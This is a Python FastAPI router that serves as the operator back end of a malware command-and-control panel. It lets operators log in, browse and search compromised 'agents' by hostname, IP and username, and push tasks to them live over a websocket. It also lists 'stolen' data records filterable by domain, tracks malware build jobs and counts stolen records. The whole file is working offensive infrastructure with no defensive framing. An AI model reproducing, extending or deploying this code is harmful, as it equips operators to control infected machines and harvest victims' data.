from __future__ import annotations

import asyncio
import uuid
from datetime import UTC, datetime

from fastapi import APIRouter, HTTPException, Query, WebSocket, WebSocketDisconnect, status
from sqlalchemy import delete, func, select, update

from app.config import settings
from app.core.deps import CurrentUser, DbSession, Operator
from app.core.hub import hub
from app.core.security import TokenError, create_panel_token, decode_token, verify_password
from app.db.models import (
    Agent,
    AgentStatus,
    BuildJob,
    PanelUser,
    StolenData,
    StolenType,
    Task,
    TaskStatus,
)
from app.schemas.agent import AgentOut, AgentPatch
from app.schemas.panel import LoginRequest, PanelUserOut, TokenPair
from app.schemas.stolen import StolenOut
from app.schemas.task import Command, TaskCreate, TaskOut

router = APIRouter()


@router.post("/login", response_model=TokenPair)
async def login(payload: LoginRequest, session: DbSession) -> TokenPair:
    user = await session.scalar(select(PanelUser).where(PanelUser.username == payload.username))
    if user is None or not user.is_active or not verify_password(payload.password, user.password_hash):
        raise HTTPException(status.HTTP_401_UNAUTHORIZED, "bad credentials")
    token = create_panel_token(user.id, user.role.value)
    return TokenPair(access_token=token, expires_in=settings.panel_token_ttl_minutes * 60)


@router.get("/me", response_model=PanelUserOut)
async def me(user: CurrentUser) -> PanelUserOut:
    return PanelUserOut(id=user.id, username=user.username, role=user.role.value)


@router.get("/agents", response_model=list[AgentOut])
async def list_agents(
    session: DbSession,
    _: CurrentUser,
    status_filter: AgentStatus | None = Query(default=None, alias="status"),
    search: str | None = None,
    pinned_first: bool = True,
    limit: int = 200,
    offset: int = 0,
) -> list[Agent]:
    stmt = select(Agent)
    if status_filter:
        stmt = stmt.where(Agent.status == status_filter)
    if search:
        pattern = f"%{search.lower()}%"
        stmt = stmt.where(
            func.lower(Agent.hostname).like(pattern)
            | func.lower(Agent.ip).like(pattern)
            | func.lower(Agent.username).like(pattern)
            | func.lower(Agent.os).like(pattern)
        )
    if pinned_first:
        stmt = stmt.order_by(Agent.pinned.desc(), Agent.last_seen.desc())
    else:
        stmt = stmt.order_by(Agent.last_seen.desc())
    return list((await session.scalars(stmt.limit(limit).offset(offset))).all())


@router.get("/agents/{agent_id}", response_model=AgentOut)
async def get_agent(agent_id: uuid.UUID, session: DbSession, _: CurrentUser) -> Agent:
    agent = await session.get(Agent, agent_id)
    if agent is None:
        raise HTTPException(status.HTTP_404_NOT_FOUND, "agent not found")
    return agent


@router.patch("/agents/{agent_id}", response_model=AgentOut)
async def patch_agent(agent_id: uuid.UUID, payload: AgentPatch, session: DbSession, _: Operator) -> Agent:
    agent = await session.get(Agent, agent_id)
    if agent is None:
        raise HTTPException(status.HTTP_404_NOT_FOUND, "agent not found")
    if payload.note is not None:
        agent.note = payload.note
    if payload.tags is not None:
        agent.tags = payload.tags
    if payload.pinned is not None:
        agent.pinned = payload.pinned
    return agent


@router.delete("/agents/{agent_id}", status_code=status.HTTP_204_NO_CONTENT)
async def delete_agent(agent_id: uuid.UUID, session: DbSession, _: Operator) -> None:
    await session.execute(delete(Agent).where(Agent.id == agent_id))
    await hub.mark_offline(agent_id)


@router.post("/tasks", response_model=TaskOut, status_code=status.HTTP_201_CREATED)
async def create_task(payload: TaskCreate, session: DbSession, user: Operator) -> Task:
    agent = await session.get(Agent, payload.agent_id)
    if agent is None:
        raise HTTPException(status.HTTP_404_NOT_FOUND, "agent not found")

    task = Task(agent_id=agent.id, command=payload.command.model_dump(), created_by=user.id)
    session.add(task)
    await session.flush()

    await hub.publish(
        "task_created", {"task_id": str(task.id), "agent_id": str(agent.id), "command": task.command}
    )

    delivered = False
    if hub.is_online(agent.id):
        delivered = await hub.dispatch(
            agent.id, {"event": "task", "seq": task.seq, "data": {"id": str(task.id), "seq": task.seq, "command": task.command}}
        )
    if delivered:
        task.status = TaskStatus.SENT
        task.sent_at = datetime.now(UTC)
        await hub.publish("task_sent", {"task_id": str(task.id)}, agent_id=agent.id)
    return task


@router.get("/tasks", response_model=list[TaskOut])
async def list_tasks(
    session: DbSession,
    _: CurrentUser,
    agent_id: uuid.UUID | None = None,
    task_status: TaskStatus | None = Query(default=None, alias="status"),
    limit: int = 100,
) -> list[Task]:
    stmt = select(Task).order_by(Task.seq.desc()).limit(min(limit, 500))
    if agent_id:
        stmt = stmt.where(Task.agent_id == agent_id)
    if task_status:
        stmt = stmt.where(Task.status == task_status)
    return list((await session.scalars(stmt)).all())


@router.post("/tasks/{task_id}/cancel", status_code=status.HTTP_204_NO_CONTENT)
async def cancel_task(task_id: uuid.UUID, session: DbSession, _: Operator) -> None:
    result = await session.execute(
        update(Task)
        .where(Task.id == task_id, Task.status.in_([TaskStatus.PENDING, TaskStatus.SENT]))
        .values(status=TaskStatus.CANCELLED, finished_at=datetime.now(UTC))
    )
    if result.rowcount == 0:
        raise HTTPException(status.HTTP_409_CONFLICT, "task not cancellable")
    await hub.publish("task_cancelled", {"task_id": str(task_id)})


@router.get("/stolen", response_model=list[StolenOut])
async def list_stolen(
    session: DbSession,
    _: CurrentUser,
    agent_id: uuid.UUID | None = None,
    data_type: StolenType | None = Query(default=None, alias="type"),
    domain: str | None = None,
    limit: int = 200,
    offset: int = 0,
) -> list[StolenData]:
    stmt = select(StolenData).order_by(StolenData.created_at.desc()).limit(min(limit, 1000)).offset(offset)
    if agent_id:
        stmt = stmt.where(StolenData.agent_id == agent_id)
    if data_type:
        stmt = stmt.where(StolenData.type == data_type)
    if domain:
        stmt = stmt.where(StolenData.domain.ilike(f"%{domain}%"))
    return list((await session.scalars(stmt)).all())


@router.get("/builds")
async def list_builds(session: DbSession, _: CurrentUser) -> list[dict]:
    rows = (await session.scalars(select(BuildJob).order_by(BuildJob.created_at.desc()).limit(50))).all()
    return [
        {
            "id": str(b.id),
            "status": b.status.value,
            "progress": b.progress,
            "artifact_name": b.artifact_name,
            "size": b.size,
            "created_at": b.created_at.isoformat(),
        }
        for b in rows
    ]


@router.get("/stats")
async def stats(session: DbSession, _: CurrentUser) -> dict:
    online = await session.scalar(select(func.count(Agent.id)).where(Agent.status == AgentStatus.ONLINE))
    total = await session.scalar(select(func.count(Agent.id)))
    stolen = await session.scalar(select(func.count(StolenData.id)))
    pending = await session.scalar(select(func.count(Task.id)).where(Task.status == TaskStatus.PENDING))
    return {
        "agents_online": online or 0,
        "agents_total": total or 0,
        "stolen_records": stolen or 0,
        "tasks_pending": pending or 0,
        **(await hub.stats()),
    }


# ---------- websocket bridge ----------

@router.websocket("/ws/panel")
async def panel_ws(ws: WebSocket, token: str = Query(...)) -> None:
    try:
        payload = decode_token(token, "panel")
        user_id = uuid.UUID(payload["sub"])
    except (TokenError, KeyError, ValueError):
        await ws.close(code=4401)
        return

    from app.db.session import SessionLocal

    async with SessionLocal() as session:
        user = await session.get(PanelUser, user_id)
        if user is None or not user.is_active:
            await ws.close(code=4403)
            return
        role = user.role.value

    await ws.accept()
    link = await hub.add_panel(user_id, role, ws)

    async def writer() -> None:
        while True:
            message = await link.queue.get()
            await ws.send_json(message)

    async def reader() -> None:
        while True:
            raw = await ws.receive_json()
            kind = raw.get("type")
            if kind == "subscribe":
                link.subscriptions = {uuid.UUID(a) for a in raw.get("agent_ids", [])}
                await ws.send_json({"type": "subscribed", "payload": {"count": len(link.subscriptions)}})
            elif kind == "ping":
                await ws.send_json({"type": "pong", "payload": {}})
            elif kind == "task":
                async with SessionLocal() as session:
                    agent_id = uuid.UUID(raw["agent_id"])
                    command = Command(cmd=raw["cmd"], args=raw.get("args") or {})
                    task = Task(agent_id=agent_id, command=command.model_dump(), created_by=user_id)
                    session.add(task)
                    await session.commit()
                    delivered = hub.is_online(agent_id) and await hub.dispatch(
                        agent_id,
                        {"event": "task", "seq": task.seq, "data": {"id": str(task.id), "seq": task.seq, "command": task.command}},
                    )
                    if delivered:
                        await session.execute(
                            update(Task).where(Task.id == task.id).values(status=TaskStatus.SENT, sent_at=datetime.now(UTC))
                        )
                        await session.commit()
                    await ws.send_json({"type": "task_queued", "payload": {"task_id": str(task.id), "delivered": delivered}})

    tasks = [asyncio.create_task(writer()), asyncio.create_task(reader())]
    try:
        await asyncio.wait(tasks, return_when=asyncio.FIRST_COMPLETED)
    except WebSocketDisconnect:
        pass
    finally:
        for t in tasks:
            t.cancel()
        await asyncio.gather(*tasks, return_exceptions=True)
        await hub.remove_panel(link.id)
